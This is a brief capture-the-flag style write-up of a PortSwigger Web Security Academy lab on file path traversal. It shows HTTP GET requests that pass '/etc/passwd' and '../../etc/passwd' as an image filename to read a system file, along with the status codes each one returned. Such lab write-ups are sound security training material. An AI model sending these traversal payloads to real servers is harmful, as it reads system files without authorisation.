# Lab: File path traversal, simple case

> **Platform:** PortSwigger Web Security Academy  
> **Module:** Path Traversal
> **Lab:** File path traversal, simple case
> **Link:** https://portswigger.net/web-security/file-path-traversal/lab-simple 
> **Goal:** Exploit a path traversal vulnerability in image file path. 
---

# Methodology
* I identified the image fetching endpoints.
```http
GET /image?filename=8.jpg HTTP/2
```
![image fetching GET request](/images/1.png)

* Since I don't know the directory structure, i tried root path traversal first
```
GET /image?filename=/etc/passwd HTTP/2
```
It returned a bad request 400 status code.

![failed root path traversal](images/2.png)

* Then I tried reaching root using parent directory reference `..`. 
```
GET /image?filename=../etc/passwd HTTP/2

GET /image?filename=../../etc/passwd HTTP/2

GET /image?filename=../../etc/passwd HTTP/2

For the above request, it returned 200 status code!
```

![successful path traversal ](images/3.png)
